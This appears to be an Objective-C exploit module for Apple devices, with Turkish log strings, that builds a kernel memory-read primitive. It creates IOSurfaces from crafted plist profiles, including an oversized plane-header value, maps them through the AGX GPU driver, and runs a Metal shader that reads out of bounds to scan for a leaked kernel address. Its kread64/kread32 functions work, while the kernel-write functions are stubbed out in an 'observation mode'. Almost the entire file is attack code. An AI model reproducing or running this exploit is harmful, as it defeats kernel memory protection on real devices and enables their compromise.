#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurfaceRef.h>
#import <Metal/Metal.h>
#include <stdarg.h>
#include <string.h>
#include "kernel_rw.h"
#include "PanicPrevention.h"

static io_connect_t gConn = 0;
static io_connect_t gAgxConn = 0;
static io_connect_t gAgxMode2Conn = 0;
static uint32_t gCtrlSid = 0;
static uint32_t gF1Sid = 0;
static IOSurfaceRef gSurf = NULL;
static id<MTLDevice> gDev = nil;
static id<MTLCommandQueue> gQueue = nil;
static id<MTLBuffer> gF1Buf = nil;
static id<MTLBuffer> gScratchOutBuf = nil;
static id<MTLComputePipelineState> gRd64Pso = nil;

static uint64_t gAgxVa = 0;
static uint64_t gRawGpuVa = 0;
static uint64_t gAgxSpan = 0;
static uint64_t gMode2GpuVa = 0;
static uint64_t gMode2Span = 0;

static const krw_provider_t *gCustomProvider = NULL;
static krw_log_callback_t gKrwLogCb = NULL;
static uint64_t gKernelBase = 0;
static uint64_t gKernelSlide = 0;

void krw_register_provider(const krw_provider_t *provider) {
    gCustomProvider = provider;
}

void krw_set_log_callback(krw_log_callback_t cb) {
    gKrwLogCb = cb;
}

static void observer_log(NSString *fmt, ...) {
    if (!fmt) return;
    va_list args;
    va_start(args, fmt);
    NSString *msg = [[NSString alloc] initWithFormat:fmt arguments:args];
    va_end(args);

    NSLog(@"[ObserverKRW] %@", msg);
    krw_log_callback_t cb = gKrwLogCb;
    if (cb) {
        NSString *tagged = [NSString stringWithFormat:@"[ObserverKRW] %@", msg];
        cb(tagged.UTF8String);
    }
}

uint64_t krw_get_kernel_base(void) {
    return gKernelBase;
}

uint64_t krw_get_kernel_slide(void) {
    return gKernelSlide;
}

uint64_t krw_get_agx_va(void) {
    return (gRawGpuVa != 0) ? gRawGpuVa : gAgxVa;
}

uint64_t krw_get_agx_span(void) {
    return gAgxSpan;
}

static bool verify_kernel_va_range(uint64_t va) {
    return (va >= 0xFFFFFF8000000000ULL && (va & 0x7ULL) == 0);
}

static NSString *normal_xml(void) {
    return @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
           "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
           "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
           "<plist version=\"1.0\"><dict>"
           "<key>IOSurfaceWidth</key><integer>64</integer>"
           "<key>IOSurfaceHeight</key><integer>64</integer>"
           "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
           "</dict></plist>\n";
}

static NSArray<NSString *> *f1_xml_profiles(void) {
    NSString *p0 = @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
           "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
           "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
           "<plist version=\"1.0\"><dict>"
           "<key>IOSurfaceWidth</key><integer>64</integer>"
           "<key>IOSurfaceHeight</key><integer>64</integer>"
           "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
           "<key>IOSurfaceAllocSize</key><integer>65536</integer>"
           "<key>IOSurfaceSliceCount</key><integer>4</integer>"
           "<key>IOSurfacePlaneInfo</key><array><dict>"
           "<key>IOSurfacePlaneWidth</key><integer>64</integer>"
           "<key>IOSurfacePlaneHeight</key><integer>64</integer>"
           "<key>IOSurfacePlaneBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePlaneBytesPerRow</key><integer>512</integer>"
           "<key>IOSurfacePlaneSize</key><integer>65536</integer>"
           "<key>IOSurfacePlaneCompressionType</key><integer>4</integer>"
           "<key>IOSurfacePlaneDataRegionBytesPerSlice</key><integer>16384</integer>"
           "<key>IOSurfacePlaneHeaderRegionBytesPerSlice</key><integer>1073741824</integer>"
           "</dict></array></dict></plist>\n";

    NSString *p1 = @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
           "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
           "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
           "<plist version=\"1.0\"><dict>"
           "<key>IOSurfaceWidth</key><integer>64</integer>"
           "<key>IOSurfaceHeight</key><integer>64</integer>"
           "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
           "<key>IOSurfaceAllocSize</key><integer>65536</integer>"
           "<key>IOSurfaceSliceCount</key><integer>4</integer>"
           "<key>IOSurfacePlaneInfo</key><array><dict>"
           "<key>IOSurfacePlaneWidth</key><integer>64</integer>"
           "<key>IOSurfacePlaneHeight</key><integer>64</integer>"
           "<key>IOSurfacePlaneBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePlaneBytesPerRow</key><integer>256</integer>"
           "<key>IOSurfacePlaneSize</key><integer>65536</integer>"
           "<key>IOSurfacePlaneCompressionType</key><integer>2</integer>"
           "<key>IOSurfacePlaneDataRegionBytesPerSlice</key><integer>16384</integer>"
           "<key>IOSurfacePlaneHeaderRegionBytesPerSlice</key><integer>4096</integer>"
           "</dict></array></dict></plist>\n";

    NSString *p2 = @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
           "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
           "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
           "<plist version=\"1.0\"><dict>"
           "<key>IOSurfaceWidth</key><integer>64</integer>"
           "<key>IOSurfaceHeight</key><integer>64</integer>"
           "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
           "<key>IOSurfaceAllocSize</key><integer>65536</integer>"
           "<key>IOSurfaceSliceCount</key><integer>4</integer>"
           "<key>IOSurfacePlaneInfo</key><array><dict>"
           "<key>IOSurfacePlaneWidth</key><integer>64</integer>"
           "<key>IOSurfacePlaneHeight</key><integer>64</integer>"
           "<key>IOSurfacePlaneBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePlaneBytesPerRow</key><integer>256</integer>"
           "<key>IOSurfacePlaneSize</key><integer>16384</integer>"
           "</dict></array></dict></plist>\n";

    NSString *p3 = @"<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
           "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
           "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
           "<plist version=\"1.0\"><dict>"
           "<key>IOSurfaceWidth</key><integer>128</integer>"
           "<key>IOSurfaceHeight</key><integer>128</integer>"
           "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
           "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
           "<key>IOSurfaceAllocSize</key><integer>65536</integer>"
           "</dict></plist>\n";

    return @[p0, p1, p2, p3];
}

static uint32_t create_surface(io_connect_t conn, NSString *xml, kern_return_t *out_kr) {
    const char *xc = xml.UTF8String;
    size_t xlen = xc ? strlen(xc) + 1 : 0;
    if (!xc || xlen > 0x1000) return 0;

    uint64_t sc[1] = {0};
    uint8_t *info = calloc(1, 0xc68);
    if (!info) return 0;
    size_t isz = 0xc68;

    kern_return_t kr = IOConnectCallMethod(conn, 0, sc, 1, xc, xlen,
                                           NULL, NULL, info, &isz);
    if (out_kr) *out_kr = kr;
    uint32_t sid = (kr == KERN_SUCCESS && isz >= 0x1c) ? *(uint32_t *)(info + 0x18) : 0;
    free(info);
    return sid;
}

static io_service_t find_agx_service(const char **out_name) {
    const char *candidates[] = {
        "AGXAcceleratorG14",
        "AGXAcceleratorG15",
        "AGXAccelerator",
        "AGXAcceleratorG14P"
    };
    for (size_t i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
        io_service_t svc = IOServiceGetMatchingService(0, IOServiceMatching(candidates[i]));
        if (svc != 0) {
            if (out_name) *out_name = candidates[i];
            observer_log(@"Eşleşen AGX servisi: %s", candidates[i]);
            return svc;
        }
    }
    if (out_name) *out_name = "none";
    return 0;
}

static uint64_t invoke_agx_sel8_on_conn(io_connect_t ac,
                                        uint32_t tag,
                                        uint32_t mode,
                                        uint32_t sid,
                                        uint64_t *out_span,
                                        kern_return_t *out_kr) {
    if (out_span) *out_span = 0;
    if (out_kr) *out_kr = KERN_FAILURE;
    if (!ac) return 0;

    uint8_t *in = calloc(1, 0x100);
    uint8_t *out_buf = calloc(1, 0x1000);
    if (!in || !out_buf) {
        free(in);
        free(out_buf);
        return 0;
    }

    *(uint32_t *)(in + 0x00) = tag;
    *(uint32_t *)(in + 0x34) = mode;
    *(uint32_t *)(in + 0x38) = sid;

    size_t osz = 0x1000;
    kern_return_t kr = IOConnectCallMethod(ac, 8, NULL, 0, in, 0x100, NULL, NULL, out_buf, &osz);
    uint64_t ga = *(uint64_t *)(out_buf + 0x00);
    uint64_t sp = *(uint64_t *)(out_buf + 0x28);

    free(in);
    free(out_buf);

    if (out_kr) *out_kr = kr;
    if (out_span) *out_span = sp;
    return (kr == KERN_SUCCESS) ? ga : 0;
}

static uint64_t agx_map(uint32_t sid, io_connect_t *out_ac, uint64_t *out_span, int *out_err) {
    *out_ac = 0;
    *out_span = 0;
    gMode2GpuVa = 0;
    gMode2Span = 0;

    const char *svcName = "none";
    io_service_t agx = find_agx_service(&svcName);
    if (!agx) {
        observer_log(@"AGX servisi bulunamadı (sid=%u)", sid);
        if (out_err) *out_err = -20;
        return 0;
    }

    io_connect_t ac = 0;
    kern_return_t kr = IOServiceOpen(agx, mach_task_self(), 1, &ac);
    if (kr != KERN_SUCCESS) {
        IOObjectRelease(agx);
        observer_log(@"IOServiceOpen(%s) başarısız: kr=0x%x", svcName, kr);
        if (out_err) *out_err = -21;
        return 0;
    }

    uint64_t sp0 = 0;
    kern_return_t kr0 = KERN_FAILURE;
    uint64_t ga0 = invoke_agx_sel8_on_conn(ac, 0x82, 0, sid, &sp0, &kr0);
    observer_log(@"AGX map yanıtı: svc=%s sel=8 mode=0 kr=0x%x ga=0x%llx span=0x%llx",
                 svcName, kr0, ga0, sp0);

    io_connect_t ac2 = 0;
    kern_return_t openKr2 = IOServiceOpen(agx, mach_task_self(), 1, &ac2);
    IOObjectRelease(agx);
    if (openKr2 == KERN_SUCCESS && ac2 != 0) {
        uint64_t sp2 = 0;
        kern_return_t kr2 = KERN_FAILURE;
        uint64_t ga2 = invoke_agx_sel8_on_conn(ac2, 0x82, 2, sid, &sp2, &kr2);
        observer_log(@"AGX mode=2 eşleme: svc=%s sel=8 kr=0x%x ga2=0x%llx span2=0x%llx",
                     svcName, kr2, ga2, sp2);
        if (kr2 == KERN_SUCCESS && ga2 != 0) {
            gAgxMode2Conn = ac2;
            gMode2GpuVa = ga2;
            gMode2Span = sp2;
        } else {
            IOServiceClose(ac2);
        }
    }

    if (kr0 != KERN_SUCCESS || ga0 == 0) {
        IOServiceClose(ac);
        if (gAgxMode2Conn) {
            IOServiceClose(gAgxMode2Conn);
            gAgxMode2Conn = 0;
            gMode2GpuVa = 0;
            gMode2Span = 0;
        }
        if (out_err) *out_err = -23;
        return 0;
    }

    *out_ac = ac;
    *out_span = sp0;
    return ga0;
}

static bool create_read_pipeline(void) {
    if (!gDev) return false;

    NSString *src =
        @"#include <metal_stdlib>\n"
        "using namespace metal;\n"
        "kernel void rd64(device ulong *buf [[buffer(0)]],\n"
        "                 device ulong *out [[buffer(1)]],\n"
        "                 constant long &delta [[buffer(2)]]) {\n"
        "  out[0] = buf[delta / 8];\n"
        "}\n";

    NSError *err = nil;
    id<MTLLibrary> lib = [gDev newLibraryWithSource:src options:nil error:&err];
    if (!lib) {
        observer_log(@"Metal library hatası: %@", err);
        return false;
    }

    id<MTLFunction> rd64Func = [lib newFunctionWithName:@"rd64"];
    if (!rd64Func) return false;

    gRd64Pso = [gDev newComputePipelineStateWithFunction:rd64Func error:&err];
    if (!gRd64Pso) return false;

    gScratchOutBuf = [gDev newBufferWithLength:16 options:MTLResourceStorageModeShared];
    return (gScratchOutBuf != nil);
}

static uint64_t raw_gpu_read64(int64_t delta, bool *out_ok) {
    if (out_ok) *out_ok = false;
    if (!gF1Buf || !gRd64Pso || !gQueue || !gScratchOutBuf) return 0;

    @autoreleasepool {
        id<MTLCommandBuffer> cb = [gQueue commandBuffer];
        id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];

        [enc setComputePipelineState:gRd64Pso];
        [enc setBuffer:gF1Buf offset:0 atIndex:0];
        [enc setBuffer:gScratchOutBuf offset:0 atIndex:1];
        [enc setBytes:&delta length:sizeof(delta) atIndex:2];
        [enc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
        [enc endEncoding];

        [cb commit];
        [cb waitUntilCompleted];

        if (cb.status == MTLCommandBufferStatusError || !gScratchOutBuf.contents) {
            return 0;
        }

        uint64_t value = 0;
        memcpy(&value, gScratchOutBuf.contents, sizeof(value));
        if (out_ok) *out_ok = true;
        return value;
    }
}

static void inspect_inner_offsets(void *surfBase, size_t surfAlloc) {
    /* 0x18020 -> 0x1500003700 ve 0x18028 -> 0x1500003600 içindeki alt 16-bit ofsetler */
    const int64_t innerDeltas[] = { 0x3600, 0x3608, 0x3610, 0x3700, 0x3708, 0x3710 };
    for (size_t i = 0; i < sizeof(innerDeltas) / sizeof(innerDeltas[0]); i++) {
        int64_t d = innerDeltas[i];
        bool ok = false;
        uint64_t gval = raw_gpu_read64(d, &ok);
        uint64_t cval = 0;
        if (surfBase && (uint64_t)d + sizeof(uint64_t) <= surfAlloc) {
            memcpy(&cval, (const uint8_t *)surfBase + d, sizeof(cval));
        }
        observer_log(@"[Inner0x%llx] gpu=0x%llx (ok=%d) cpu=0x%llx",
                     (unsigned long long)d, gval, ok ? 1 : 0, cval);
    }
}

static void scan_delta_window(int64_t startDelta,
                             int64_t endDelta,
                             int64_t step,
                             const char *tag,
                             uint64_t activeGpuVa,
                             uint32_t maxLoggedNonZero,
                             uint64_t *outKvaCandidate) {
    uint64_t samples = 0;
    uint64_t nonZeroSamples = 0;
    uint32_t loggedNonZero = 0;
    uint64_t firstNonZeroDelta = 0;
    uint64_t firstNonZeroVal = 0;
    uint64_t lastNonZeroDelta = 0;
    uint64_t lastNonZeroVal = 0;

    for (int64_t delta = startDelta; delta < endDelta; delta += step) {
        bool ok = false;
        uint64_t val = raw_gpu_read64(delta, &ok);
        if (!ok) {
            observer_log(@"[%s] GPU okuma durdu (delta=0x%llx samples=%llu nonZero=%llu)",
                         tag, delta, samples, nonZeroSamples);
            break;
        }
        samples++;

        uint64_t untagged = val | 0xFFFF000000000000ULL;

        if (val != 0) {
            if (nonZeroSamples == 0) {
                firstNonZeroDelta = (uint64_t)delta;
                firstNonZeroVal = val;
            }
            lastNonZeroDelta = (uint64_t)delta;
            lastNonZeroVal = val;
            nonZeroSamples++;

            if (loggedNonZero < maxLoggedNonZero) {
                loggedNonZero++;
                uint32_t lo32 = (uint32_t)(val & 0xFFFFFFFFULL);
                uint32_t hi32 = (uint32_t)(val >> 32);
                int64_t m0Delta = (int64_t)val - (int64_t)gRawGpuVa;
                int64_t m2Delta = (gMode2GpuVa != 0) ? ((int64_t)val - (int64_t)gMode2GpuVa) : 0;
                observer_log(@"[%s] NonZero[%u/%llu] delta=0x%llx val=0x%llx lo32=0x%x hi32=0x%x dM0=0x%llx dM2=0x%llx",
                             tag, loggedNonZero, nonZeroSamples,
                             (uint64_t)delta, val, lo32, hi32,
                             (unsigned long long)m0Delta,
                             (unsigned long long)m2Delta);
            }
        }

        if (outKvaCandidate && *outKvaCandidate == 0 &&
            (val & 0xFF00000000000000ULL) != 0 &&
            (untagged >= 0xFFFFFFE000000000ULL) &&
            (untagged < 0xFFFFFFFFFFFF0000ULL) &&
            ((untagged & 0x7ULL) == 0)) {
            uint64_t cand = untagged - (uint64_t)delta;
            observer_log(@"[%s] KVA adayı yakalandı! (gpuVa=0x%llx) delta=0x%llx val=0x%llx untagged=0x%llx base=0x%llx",
                         tag, activeGpuVa, delta, val, untagged, cand);
            *outKvaCandidate = cand;
        }
    }

    observer_log(@"[%s] Tarama bitti (0x%llx..0x%llx step=0x%llx); samples=%llu nonZero=%llu logged=%u first=(0x%llx:0x%llx) last=(0x%llx:0x%llx)",
                 tag, (uint64_t)startDelta, (uint64_t)endDelta, (uint64_t)step,
                 samples, nonZeroSamples, loggedNonZero,
                 firstNonZeroDelta, firstNonZeroVal,
                 lastNonZeroDelta, lastNonZeroVal);
}

static uint64_t observe_kva_candidates(void *surfBase, size_t surfAlloc) {
    uint64_t kvaCandidate = 0;

    inspect_inner_offsets(surfBase, surfAlloc);

    uint64_t activeVa = (gMode2GpuVa != 0) ? gMode2GpuVa : gRawGpuVa;
    const char *prefix = (gMode2GpuVa != 0) ? "m2" : "m0";
    char win18Tag[32];
    char win38Tag[32];
    snprintf(win18Tag, sizeof(win18Tag), "%s:win18k", prefix);
    snprintf(win38Tag, sizeof(win38Tag), "%s:win38k", prefix);

    gAgxVa = activeVa;
    scan_delta_window(0x18000, 0x180c0, 0x8, win18Tag, activeVa, 24, &kvaCandidate);
    scan_delta_window(0x37fe0, 0x38040, 0x8, win38Tag, activeVa, 24, &kvaCandidate);

    return kvaCandidate;
}

int krw_init(void) {
    if (gKernelBase != 0 && verify_kernel_va_range(gKernelBase)) return KRW_SUCCESS;

    if (gCustomProvider != NULL && gCustomProvider->init != NULL) {
        observer_log(@"Özel krw_provider aktif; provider->init çağrılıyor.");
        uint64_t kbase = 0;
        uint64_t kslide = 0;
        int ret = gCustomProvider->init(&kbase, &kslide);
        if (ret != KRW_SUCCESS) return ret;
        if (!verify_kernel_va_range(kbase)) {
            if (gCustomProvider->cleanup) gCustomProvider->cleanup();
            return KRW_ERR_NO_KVA_LEAK;
        }
        gKernelBase = kbase;
        gKernelSlide = kslide;
        gAgxVa = kbase;
        return KRW_SUCCESS;
    }

    io_service_t svc = IOServiceGetMatchingService(0, IOServiceMatching("IOSurfaceRoot"));
    if (!svc) {
        observer_log(@"IOSurfaceRoot servisi bulunamadı.");
        return KRW_ERR_SERVICE_NOT_FOUND;
    }

    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &gConn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) {
        observer_log(@"IOSurfaceRoot IOServiceOpen başarısız: kr=0x%x", kr);
        return KRW_ERR_OPEN_FAILED;
    }

    kern_return_t surfKr = KERN_SUCCESS;
    gCtrlSid = create_surface(gConn, normal_xml(), &surfKr);
    observer_log(@"Kontrol yüzey sid=%u kr=0x%x", gCtrlSid, surfKr);
    if (!gCtrlSid) {
        return KRW_ERR_SURFACE_CREATE;
    }

    NSArray<NSString *> *profiles = f1_xml_profiles();
    for (NSUInteger i = 0; i < profiles.count; i++) {
        kern_return_t pKr = KERN_SUCCESS;
        uint32_t sid = create_surface(gConn, profiles[i], &pKr);
        observer_log(@"Profil[%lu] -> sid=%u kr=0x%x", (unsigned long)i, sid, pKr);
        if (sid != 0) {
            gF1Sid = sid;
            break;
        }
    }

    if (!gF1Sid) {
        return KRW_ERR_F1_SURFACE;
    }

    gSurf = IOSurfaceLookup(gF1Sid);
    if (!gSurf) {
        observer_log(@"IOSurfaceLookup(sid=%u) başarısız.", gF1Sid);
        return KRW_ERR_LOOKUP;
    }

    void *base = IOSurfaceGetBaseAddress(gSurf);
    size_t alloc = IOSurfaceGetAllocSize(gSurf);
    observer_log(@"IOSurface sid=%u base=%p alloc=0x%zx", gF1Sid, base, alloc);
    if (!base || alloc < 0x10000) {
        return KRW_ERR_BASE_ADDRESS;
    }

    gDev = MTLCreateSystemDefaultDevice();
    gQueue = [gDev newCommandQueue];
    gF1Buf = [gDev newBufferWithBytesNoCopy:base
                                     length:0x10000
                                    options:MTLResourceStorageModeShared
                                deallocator:nil];

    if (!gDev || !gQueue || !gF1Buf || !create_read_pipeline()) {
        observer_log(@"Metal pipeline/buffer oluşturulamadı.");
        return KRW_ERR_METAL;
    }

    int agxErr = KRW_ERR_AGX_MAP;
    gRawGpuVa = agx_map(gF1Sid, &gAgxConn, &gAgxSpan, &agxErr);
    if (!gRawGpuVa) {
        return agxErr;
    }

    gAgxVa = (gMode2GpuVa != 0) ? gMode2GpuVa : gRawGpuVa;
    uint64_t observedKva = observe_kva_candidates(base, alloc);
    if (!verify_kernel_va_range(observedKva)) {
        return KRW_ERR_NO_KVA_LEAK;
    }

    gKernelBase = observedKva;
    gAgxVa = observedKva;
    return KRW_SUCCESS;
}

uint64_t kread64(uint64_t kaddr) {
    if (gCustomProvider != NULL && gCustomProvider->kread64 != NULL) {
        if (!pp_validate_kernel_address(kaddr)) return 0;
        if (!pp_acquire_execution_lock()) return 0;
        uint64_t val = gCustomProvider->kread64(kaddr);
        pp_release_execution_lock();
        return val;
    }

    if (!gF1Buf || !gRd64Pso || !gQueue) return 0;
    if (!pp_validate_kernel_address(kaddr)) return 0;
    if (!pp_acquire_execution_lock()) return 0;

    int64_t delta = (int64_t)(kaddr - gAgxVa);
    bool ok = false;
    uint64_t value = raw_gpu_read64(delta, &ok);

    pp_release_execution_lock();
    return ok ? value : 0;
}

bool kwrite64(uint64_t kaddr, uint64_t value) {
    (void)kaddr;
    (void)value;
    observer_log(@"Gözlem modunda kwrite64 engellendi.");
    return false;
}

uint32_t kread32(uint64_t kaddr) {
    uint64_t aligned = kaddr & ~0x7ULL;
    uint64_t val64 = kread64(aligned);
    return (kaddr & 0x4ULL) ? (uint32_t)(val64 >> 32) : (uint32_t)(val64 & 0xFFFFFFFFULL);
}

bool kwrite32(uint64_t kaddr, uint32_t value) {
    (void)kaddr;
    (void)value;
    observer_log(@"Gözlem modunda kwrite32 engellendi.");
    return false;
}

void krw_cleanup(void) {
    if (gCustomProvider != NULL && gCustomProvider->cleanup != NULL) {
        gCustomProvider->cleanup();
    }

    if (gSurf) {
        CFRelease(gSurf);
        gSurf = NULL;
    }
    gScratchOutBuf = nil;
    gF1Buf = nil;
    gRd64Pso = nil;
    gQueue = nil;
    gDev = nil;

    if (gAgxMode2Conn) {
        IOServiceClose(gAgxMode2Conn);
        gAgxMode2Conn = 0;
    }
    if (gAgxConn) {
        IOServiceClose(gAgxConn);
        gAgxConn = 0;
    }
    if (gConn) {
        IOServiceClose(gConn);
        gConn = 0;
    }
    gCtrlSid = 0;
    gF1Sid = 0;
    gAgxVa = 0;
    gRawGpuVa = 0;
    gAgxSpan = 0;
    gMode2GpuVa = 0;
    gMode2Span = 0;
    gKernelBase = 0;
    gKernelSlide = 0;
}
